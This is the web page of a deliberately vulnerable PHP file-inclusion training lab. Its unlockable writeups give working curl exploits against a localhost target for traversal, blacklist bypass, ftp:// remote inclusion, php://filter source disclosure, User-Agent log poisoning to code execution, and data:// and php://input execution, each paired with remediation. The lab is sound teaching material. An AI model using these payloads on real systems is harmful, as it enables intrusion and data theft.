<?php // serve static HTML — no PHP logic needed here ?>
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>LFI/RFI Lab</title>
  <link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Orbitron:wght@400;700;900&display=swap" rel="stylesheet" />
  <style>
    :root {
      --bg:       #05080e;
      --surface:  #0a1220;
      --border:   #0d2240;
      --accent:   #bf00ff;
      --accent2:  #ff6b35;
      --green:    #00ff88;
      --red:      #ff3366;
      --yellow:   #ffd700;
      --text:     #d0c8f5;
      --muted:    #4a4a7a;
      --font-mono: 'Share Tech Mono', monospace;
      --font-head: 'Orbitron', monospace;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; }
    body {
      background: var(--bg);
      color: var(--text);
      font-family: var(--font-mono);
      min-height: 100vh;
      overflow-x: hidden;
    }
    body::before {
      content: '';
      position: fixed; inset: 0;
      background: repeating-linear-gradient(0deg, transparent, transparent 2px, rgba(191,0,255,0.012) 2px, rgba(191,0,255,0.012) 4px);
      pointer-events: none; z-index: 9999;
    }
    body::after {
      content: '';
      position: fixed; inset: 0;
      background-image: linear-gradient(rgba(191,0,255,0.025) 1px, transparent 1px), linear-gradient(90deg, rgba(191,0,255,0.025) 1px, transparent 1px);
      background-size: 40px 40px;
      pointer-events: none; z-index: 0;
    }
    .container { max-width: 1100px; margin: 0 auto; padding: 0 20px; position: relative; z-index: 1; }

    header { border-bottom: 1px solid var(--border); padding: 24px 0 0; }
    .header-inner { display: flex; align-items: center; justify-content: space-between; flex-wrap: wrap; gap: 12px; padding-bottom: 20px; }
    .logo { font-family: var(--font-head); font-size: 1.6rem; font-weight: 900; letter-spacing: 0.08em; color: var(--accent); text-shadow: 0 0 20px rgba(191,0,255,0.5); }
    .logo span { color: var(--accent2); }
    .status-bar { display: flex; align-items: center; gap: 20px; font-size: 0.75rem; color: var(--muted); }
    .status-dot { display: inline-block; width: 8px; height: 8px; border-radius: 50%; background: var(--green); box-shadow: 0 0 8px var(--green); animation: pulse 2s infinite; }
    @keyframes pulse { 0%,100%{opacity:1} 50%{opacity:0.4} }
    .score-display { font-family: var(--font-head); font-size: 0.85rem; color: var(--accent); }

    .tabs { display: flex; border-bottom: 1px solid var(--border); margin-top: 0; }
    .tab { padding: 10px 24px; font-family: var(--font-mono); font-size: 0.8rem; letter-spacing: 0.1em; color: var(--muted); cursor: pointer; border-bottom: 2px solid transparent; border-top: none; border-left: none; border-right: none; background: none; text-transform: uppercase; transition: all 0.2s; }
    .tab:hover { color: var(--accent); }
    .tab.active { color: var(--accent); border-bottom-color: var(--accent); }

    .view { display: none; padding: 28px 0; }
    .view.active { display: block; }

    .progress-section { margin-bottom: 28px; padding: 20px 24px; background: var(--surface); border: 1px solid var(--border); display: flex; align-items: center; gap: 24px; flex-wrap: wrap; }
    .progress-label { font-family: var(--font-head); font-size: 0.75rem; letter-spacing: 0.1em; color: var(--muted); white-space: nowrap; }
    .progress-bar-wrap { flex: 1; min-width: 120px; height: 6px; background: var(--border); }
    .progress-bar-fill { height: 100%; background: linear-gradient(90deg, var(--accent), var(--green)); transition: width 0.6s ease; box-shadow: 0 0 8px rgba(191,0,255,0.4); }
    .progress-count { font-family: var(--font-head); font-size: 1.1rem; font-weight: 700; color: var(--accent); }

    .challenge-grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(320px, 1fr)); gap: 16px; }
    .challenge-card { background: var(--surface); border: 1px solid var(--border); padding: 20px; position: relative; transition: border-color 0.2s, box-shadow 0.2s; }
    .challenge-card::before { content: ''; position: absolute; top: 0; left: 0; width: 3px; height: 100%; background: var(--muted); transition: background 0.2s; }
    .challenge-card:hover { border-color: var(--accent); box-shadow: 0 0 20px rgba(191,0,255,0.1); }
    .challenge-card:hover::before { background: var(--accent); }
    .challenge-card.solved { border-color: rgba(0,255,136,0.3); }
    .challenge-card.solved::before { background: var(--green); }
    .card-header { display: flex; justify-content: space-between; align-items: flex-start; margin-bottom: 12px; }
    .card-id { font-family: var(--font-head); font-size: 0.65rem; color: var(--muted); letter-spacing: 0.15em; }
    .badge { font-size: 0.65rem; padding: 3px 8px; border: 1px solid; letter-spacing: 0.08em; text-transform: uppercase; }
    .badge-easy   { color: var(--green);  border-color: var(--green);  }
    .badge-medium { color: var(--yellow); border-color: var(--yellow); }
    .badge-hard   { color: var(--red);    border-color: var(--red);    }
    .card-title { font-family: var(--font-head); font-size: 0.95rem; font-weight: 700; color: var(--text); margin-bottom: 6px; letter-spacing: 0.04em; }
    .card-category { font-size: 0.72rem; color: var(--muted); margin-bottom: 12px; }
    .card-endpoint { font-size: 0.72rem; color: var(--accent2); background: rgba(255,107,53,0.08); padding: 4px 8px; margin-bottom: 10px; border-left: 2px solid var(--accent2); }
    .card-hint { font-size: 0.72rem; color: var(--muted); line-height: 1.5; }
    .solved-banner { display: none; align-items: center; gap: 8px; margin-top: 12px; padding-top: 12px; border-top: 1px solid rgba(0,255,136,0.2); font-size: 0.72rem; color: var(--green); }
    .challenge-card.solved .solved-banner { display: flex; }

    .flag-section { margin-top: 32px; padding: 24px; background: var(--surface); border: 1px solid var(--border); }
    .flag-section h3 { font-family: var(--font-head); font-size: 0.85rem; letter-spacing: 0.1em; color: var(--accent); margin-bottom: 16px; }
    .flag-form { display: flex; gap: 10px; flex-wrap: wrap; }
    .flag-input { flex: 1; min-width: 240px; background: var(--bg); border: 1px solid var(--border); color: var(--text); font-family: var(--font-mono); font-size: 0.85rem; padding: 10px 14px; outline: none; transition: border-color 0.2s; }
    .flag-input:focus { border-color: var(--accent); }
    .flag-input::placeholder { color: var(--muted); }
    .btn { padding: 10px 20px; font-family: var(--font-mono); font-size: 0.8rem; letter-spacing: 0.1em; text-transform: uppercase; cursor: pointer; border: 1px solid; background: none; transition: all 0.2s; }
    .btn-primary { color: var(--accent); border-color: var(--accent); }
    .btn-primary:hover { background: rgba(191,0,255,0.1); box-shadow: 0 0 15px rgba(191,0,255,0.2); }
    .flag-result { margin-top: 10px; font-size: 0.8rem; padding: 8px 12px; display: none; }
    .flag-result.success { display: block; background: rgba(0,255,136,0.08); border-left: 3px solid var(--green); color: var(--green); }
    .flag-result.error   { display: block; background: rgba(255,51,102,0.08); border-left: 3px solid var(--red);   color: var(--red); }

    .writeup-container { display: flex; gap: 20px; flex-wrap: wrap; }
    .writeup-list { width: 220px; flex-shrink: 0; }
    .writeup-list-item { padding: 10px 14px; font-size: 0.78rem; color: var(--muted); border-left: 2px solid var(--border); cursor: pointer; transition: all 0.2s; margin-bottom: 4px; }
    .writeup-list-item:hover, .writeup-list-item.active { color: var(--accent); border-left-color: var(--accent); background: rgba(191,0,255,0.05); }
    .writeup-content { flex: 1; min-width: 280px; background: var(--surface); border: 1px solid var(--border); padding: 24px; }
    .writeup-content h2 { font-family: var(--font-head); font-size: 1rem; letter-spacing: 0.06em; color: var(--accent); margin-bottom: 6px; }
    .wc-meta { font-size: 0.72rem; color: var(--muted); margin-bottom: 20px; }
    .writeup-content h4 { font-size: 0.78rem; color: var(--accent2); letter-spacing: 0.1em; text-transform: uppercase; margin: 18px 0 8px; }
    .writeup-content p { font-size: 0.8rem; color: var(--text); line-height: 1.7; margin-bottom: 10px; }
    pre { background: var(--bg); border: 1px solid var(--border); border-left: 3px solid var(--accent2); padding: 12px 16px; font-family: var(--font-mono); font-size: 0.75rem; color: var(--accent2); overflow-x: auto; margin: 10px 0; white-space: pre; }
    .locked-writeup { text-align: center; padding: 40px; color: var(--muted); }
    .locked-writeup .lock-icon { font-size: 2.5rem; margin-bottom: 12px; display: block; }

    .about-content { max-width: 700px; }
    .about-content h2 { font-family: var(--font-head); font-size: 1.1rem; letter-spacing: 0.08em; color: var(--accent); margin-bottom: 16px; }
    .about-content p { font-size: 0.82rem; line-height: 1.8; color: var(--text); margin-bottom: 14px; }
    .tech-list { margin: 16px 0; padding-left: 0; list-style: none; }
    .tech-list li { font-size: 0.8rem; color: var(--text); padding: 6px 0; border-bottom: 1px solid var(--border); display: flex; gap: 12px; }
    .tech-list li::before { content: '▸'; color: var(--accent); flex-shrink: 0; }
    .tech-list span { color: var(--muted); }

    #boot-overlay { position: fixed; inset: 0; background: var(--bg); z-index: 10000; display: flex; align-items: center; justify-content: center; }
    #boot-text { font-family: var(--font-mono); color: #bf00ff; width: min(480px, 90vw); }
    #boot-text .line { opacity: 0; margin-bottom: 4px; white-space: pre; }

    @media (max-width: 600px) { .logo { font-size: 1.1rem; } .challenge-grid { grid-template-columns: 1fr; } }
  </style>
</head>
<body>

<div id="boot-overlay">
  <div id="boot-text"></div>
</div>

<div class="container">
  <header>
    <div class="header-inner">
      <div class="logo">LFI<span>/RFI</span> LAB <span style="font-size:0.5rem; color:var(--muted); letter-spacing:0.1em; vertical-align:middle;">by Akhil</span></div>    
      <div class="status-bar">
        <span><span class="status-dot"></span>&nbsp;SYSTEM ONLINE</span>
        <span class="score-display" id="score-display">0 / 8 SOLVED</span>
      </div>
    </div>
    <div class="tabs">
      <button class="tab active" data-view="challenges">Challenges</button>
      <button class="tab" data-view="writeups">Writeups</button>
      <button class="tab" data-view="about">About</button>
    </div>
  </header>

  <div class="view active" id="view-challenges">
    <div class="progress-section">
      <span class="progress-label">PROGRESS</span>
      <div class="progress-bar-wrap"><div class="progress-bar-fill" id="progress-fill" style="width:0%"></div></div>
      <span class="progress-count" id="progress-count">0 / 8</span>
    </div>
    <div class="challenge-grid" id="challenge-grid"></div>
    <div class="flag-section">
      <h3>&#x25B8; SUBMIT FLAG</h3>
      <div class="flag-form">
        <input class="flag-input" id="flag-input" type="text" placeholder="FLAG{...}" spellcheck="false" autocomplete="off" />
        <button class="btn btn-primary" id="flag-submit">Submit</button>
      </div>
      <div class="flag-result" id="flag-result"></div>
    </div>
  </div>

  <div class="view" id="view-writeups">
    <div class="writeup-container">
      <div class="writeup-list" id="writeup-list"></div>
      <div class="writeup-content" id="writeup-content">
        <p style="color:var(--muted); font-size:0.8rem;">Select a challenge to view its writeup.<br>Writeups unlock after solving.</p>
      </div>
    </div>
  </div>

  <div class="view" id="view-about">
    <div class="about-content">
      <h2>ABOUT THIS LAB</h2>
      <p>8 real-world file inclusion and directory traversal vulnerabilities running on a deliberately misconfigured PHP/Apache stack.</p>
      <ul class="tech-list">
        <li>Basic LFI <span>— direct include() with no sanitization</span></li>
        <li>LFI + extension append <span>— .php suffix bypass via path traversal</span></li>
        <li>Directory listing <span>— Apache Options +Indexes misconfiguration</span></li>
        <li>Blacklist bypass <span>— str_replace("../") defeated by nesting</span></li>
        <li>Remote File Inclusion <span>— protocol filter bypass (ftp://, //)</span></li>
        <li>php://filter wrapper <span>— read PHP source as base64</span></li>
        <li>Log poisoning <span>— User-Agent injection → LFI RCE chain</span></li>
        <li>data:// & php://input <span>— fileless PHP execution via wrappers</span></li>
      </ul>
      <p>Stack: PHP 8.1, Apache 2, <code style="color:var(--accent2)">allow_url_include=On</code>. All challenges are solvable with curl.</p>
    </div>
  </div>
</div>

<script>
const STORAGE_KEY = 'lfilab_solved';
let challenges = [];

const WRITEUPS = {
  1: {
    vuln: 'Direct LFI — include() with no sanitization',
    description: 'The ?page= parameter is passed verbatim to PHP\'s include(). Any file readable by www-data can be included and its output returned.',
    steps: 'Discover the target filename via a wordlist fuzz (wordlists/lfi-targets.txt), then read /app_secret.txt directly.',
    curl: `curl "http://localhost:9091/challenge/1/?page=/app_secret.txt"`,
    remediation: 'Never pass user input to include/require. Use a whitelist of allowed page names mapped to hardcoded file paths.',
  },
  2: {
    vuln: 'LFI with .php extension appending',
    description: 'The app prepends pages/ and appends .php. The fallback path (../../$page) allows escape via traversal without needing the .php suffix.',
    steps: 'The target filename is disclosed in Challenge 6\'s source comment (solve that first via php://filter). Then use path traversal in the fallback branch to reach it.',
    curl: `curl "http://localhost:9091/challenge/2/?page=../../../../../../lfi_secret2.txt"`,
    remediation: 'Remove fallback includes. Validate that the resolved path starts with the expected base directory using realpath().',
  },
  3: {
    vuln: 'Apache directory listing enabled',
    description: 'The /challenge/3/files/ directory has Options +Indexes set in the Apache vhost. Anyone can browse the file tree and download sensitive files.',
    steps: 'Browse to /challenge/3/files/ — the flag is in flag.txt.',
    curl: `curl "http://localhost:9091/challenge/3/files/"\ncurl "http://localhost:9091/challenge/3/files/flag.txt"`,
    remediation: 'Set Options -Indexes globally. Never expose file listings in production. Use .htaccess to deny access to sensitive directories.',
  },
  4: {
    vuln: 'Blacklist bypass via nested traversal sequences',
    description: 'str_replace removes "../" once, but does not loop. Nesting the sequence "....//....//etc/passwd" becomes "..//..//etc/passwd" after one pass — still traversable.',
    steps: 'Nest the traversal so one str_replace pass still leaves a valid path. Failed attempts leak the real resolved path via a PHP warning (no file_exists() guard) — use that to confirm your depth.',
    curl: `curl "http://localhost:9091/challenge/4/?page=....//....//....//....//....//....//lfi_secret4.txt"`,
    remediation: 'Use realpath() and assert the resolved path starts with the allowed base. Never use str_replace for security-critical path sanitization.',
  },
  5: {
    vuln: 'RFI via protocol filter bypass',
    description: 'http:// and https:// are blocked by regex. PHP\'s include() also supports ftp:// and protocol-relative URLs (//). Host a PHP file and include it via an allowed scheme.',
    steps: 'A payload host is bundled with this lab (rfi-host container, serving flag.php over FTP). Include it via ftp:// to bypass the http(s):// filter.',
    curl: `curl "http://localhost:9091/challenge/5/?url=ftp://rfi-host/flag.php"`,
    remediation: 'Disable allow_url_include in php.ini. Validate input against a strict whitelist. Never pass user input to include().',
  },
  6: {
    vuln: 'php://filter — read PHP source as base64',
    description: 'php://filter is a PHP stream wrapper that transforms file content before returning it. Using convert.base64-encode, PHP source files can be read as base64 without being executed.',
    steps: 'Use php://filter to base64-encode secret_config.php, then decode the output.',
    curl: `curl "http://localhost:9091/challenge/6/?page=php://filter/convert.base64-encode/resource=secret_config.php"\n# Then: echo "<base64>" | base64 -d`,
    remediation: 'Disable allow_url_fopen and use a whitelist. Disable dangerous stream wrappers via a custom stream wrapper filter or WAF rule.',
  },
  7: {
    vuln: 'Log poisoning via User-Agent injection → LFI RCE',
    description: 'The app logs the raw User-Agent to /var/log/lfilab/app.log. By injecting PHP code into User-Agent, then including the log via LFI, arbitrary PHP executes.',
    steps: 'Step 1: poison the log. Step 2: include the log file.',
    curl: `# Step 1: Inject PHP into User-Agent\ncurl -A '<?php readfile("/var/lfilab_rce_secret.txt"); ?>' "http://localhost:9091/challenge/7/"\n\n# Step 2: Include the log to execute the injected code\ncurl "http://localhost:9091/challenge/7/?page=/var/log/lfilab/app.log"`,
    remediation: 'Never log raw user-supplied input. Sanitize/encode log data. Ensure log files are not in web-accessible or includeable paths.',
  },
  8: {
    vuln: 'Fileless PHP execution via data:// and php://input',
    description: 'data:// allows inline data URIs as include targets. php://input reads the raw POST body. Both allow PHP execution without any file on disk.',
    steps: 'Use data:// with base64-encoded PHP, or php://input with a POST body.',
    curl: `# data:// method (base64 of <?php readfile("/var/lfilab_wrapper_secret.txt"); ?>)\n# Use -G/--data-urlencode so curl doesn't choke on ; and , in the URI\ncurl -G "http://localhost:9091/challenge/8/" --data-urlencode "page=data://text/plain;base64,PD9waHAgcmVhZGZpbGUoIi92YXIvbGZpbGFiX3dyYXBwZXJfc2VjcmV0LnR4dCIpOyA/Pg=="\n\n# php://input method\ncurl -X POST "http://localhost:9091/challenge/8/?page=php://input" \\\n  --data '<?php readfile("/var/lfilab_wrapper_secret.txt"); ?>'`,
    remediation: 'Disable allow_url_include. Disable data:// and other dangerous wrappers. Use open_basedir restriction to limit includeable paths.',
  },
};

function getSolved() { try { return JSON.parse(localStorage.getItem(STORAGE_KEY)) || []; } catch { return []; } }
function addSolved(id) { const s = getSolved(); if (!s.includes(id)) { s.push(id); localStorage.setItem(STORAGE_KEY, JSON.stringify(s)); } }

function renderChallenges() {
  const grid = document.getElementById('challenge-grid');
  const solved = getSolved();
  grid.innerHTML = '';
  challenges.forEach(c => {
    const isSolved = solved.includes(c.id);
    const badgeClass = {Easy:'badge-easy',Medium:'badge-medium',Hard:'badge-hard'}[c.difficulty];
    const div = document.createElement('div');
    div.className = 'challenge-card' + (isSolved ? ' solved' : '');
    div.innerHTML = `
      <div class="card-header">
        <span class="card-id">CHALLENGE #${String(c.id).padStart(2,'0')}</span>
        <span class="badge ${badgeClass}">${c.difficulty}</span>
      </div>
      <div class="card-title">${c.title}</div>
      <div class="card-category">${c.category}</div>
      <div class="card-endpoint">${c.endpoint}</div>
      <div class="card-hint">${c.hint}</div>
      <div class="solved-banner">&#x2713; SOLVED &mdash; flag captured</div>
    `;
    grid.appendChild(div);
  });
  updateProgress();
}

function updateProgress() {
  const solved = getSolved();
  const total = challenges.length || 8;
  const pct = (solved.length / total) * 100;
  document.getElementById('progress-fill').style.width = pct + '%';
  document.getElementById('progress-count').textContent = `${solved.length} / ${total}`;
  document.getElementById('score-display').textContent = `${solved.length} / ${total} SOLVED`;
}

function renderWriteupList() {
  const el = document.getElementById('writeup-list');
  const solved = getSolved();
  el.innerHTML = '';
  challenges.forEach(c => {
    const isSolved = solved.includes(c.id);
    const item = document.createElement('div');
    item.className = 'writeup-list-item';
    item.textContent = `#${String(c.id).padStart(2,'0')} ${c.title}`;
    if (!isSolved) item.style.opacity = '0.4';
    item.addEventListener('click', () => showWriteup(c, isSolved));
    el.appendChild(item);
  });
}

function showWriteup(c, unlocked) {
  document.querySelectorAll('.writeup-list-item').forEach((el, i) => {
    el.classList.toggle('active', challenges[i]?.id === c.id);
  });
  const el = document.getElementById('writeup-content');
  if (!unlocked) {
    el.innerHTML = `<div class="locked-writeup"><span class="lock-icon">&#x1F512;</span><p style="color:var(--muted);font-size:0.8rem;">Solve challenge #${c.id} to unlock this writeup.</p></div>`;
    return;
  }
  const w = WRITEUPS[c.id];
  el.innerHTML = `
    <h2>${c.title}</h2>
    <div class="wc-meta">${c.category} &nbsp;|&nbsp; ${c.difficulty}</div>
    <h4>Vulnerability</h4><p>${w.vuln}</p>
    <h4>Description</h4><p>${w.description}</p>
    <h4>Steps</h4><p>${w.steps}</p>
    <h4>curl PoC</h4><pre>${w.curl}</pre>
    <h4>Remediation</h4><p>${w.remediation}</p>
  `;
}

async function submitFlag() {
  const input = document.getElementById('flag-input');
  const result = document.getElementById('flag-result');
  const flag = input.value.trim();
  if (!flag) return;
  result.className = 'flag-result'; result.style.display = 'none';
  try {
    const res = await fetch(`/api/verify.php?flag=${encodeURIComponent(flag)}`);
    const data = await res.json();
    if (data.valid) {
      const solved = getSolved();
      if (solved.includes(data.challengeId)) {
        result.textContent = `> Flag already captured for challenge #${data.challengeId}.`;
        result.className = 'flag-result error';
      } else {
        addSolved(data.challengeId);
        result.textContent = `> Challenge #${data.challengeId} solved! Flag accepted.`;
        result.className = 'flag-result success';
        renderChallenges(); renderWriteupList();
      }
      input.value = '';
    } else {
      result.textContent = '> Invalid flag. Keep trying.';
      result.className = 'flag-result error';
    }
    result.style.display = 'block';
  } catch {
    result.textContent = '> Error submitting flag.';
    result.className = 'flag-result error';
    result.style.display = 'block';
  }
}

document.querySelectorAll('.tab').forEach(tab => {
  tab.addEventListener('click', () => {
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    document.querySelectorAll('.view').forEach(v => v.classList.remove('active'));
    tab.classList.add('active');
    document.getElementById('view-' + tab.dataset.view).classList.add('active');
    if (tab.dataset.view === 'writeups') renderWriteupList();
  });
});

document.getElementById('flag-submit').addEventListener('click', submitFlag);
document.getElementById('flag-input').addEventListener('keydown', e => { if (e.key === 'Enter') submitFlag(); });

const bootLines = [
  '> Initializing LFI/RFI Lab...',
  '> Loading PHP 8.1 runtime.............[OK]',
  '> allow_url_include=On................[WARN]',
  '> allow_url_fopen=On..................[WARN]',
  '> display_errors=On...................[WARN]',
  '> Apache directory listing armed......[WARN]',
  '> 8 vulnerabilities loaded............[OK]',
  '',
  '> WARNING: Intentionally vulnerable system.',
  '> AUTHORIZED TESTING ONLY.',
  '',
  '> System ready. Begin exploitation.',
];

async function runBoot() {
  const el = document.getElementById('boot-text');
  for (const line of bootLines) {
    const div = document.createElement('div');
    div.className = 'line';
    div.textContent = line || ' ';
    el.appendChild(div);
    await new Promise(r => setTimeout(r, 75));
    div.style.opacity = '1';
  }
  await new Promise(r => setTimeout(r, 400));
  const overlay = document.getElementById('boot-overlay');
  overlay.style.transition = 'opacity 0.5s';
  overlay.style.opacity = '0';
  await new Promise(r => setTimeout(r, 500));
  overlay.style.display = 'none';
}

async function init() {
  runBoot();
  try {
    const res = await fetch('/api/challenges.php');
    const data = await res.json();
    challenges = data.challenges;
  } catch {
    challenges = Array.from({length:8}, (_,i) => ({id:i+1,title:`Challenge ${i+1}`,category:'Unknown',difficulty:'Medium',endpoint:'',hint:''}));
  }
  renderChallenges();
}

init();
</script>
</body>
</html>
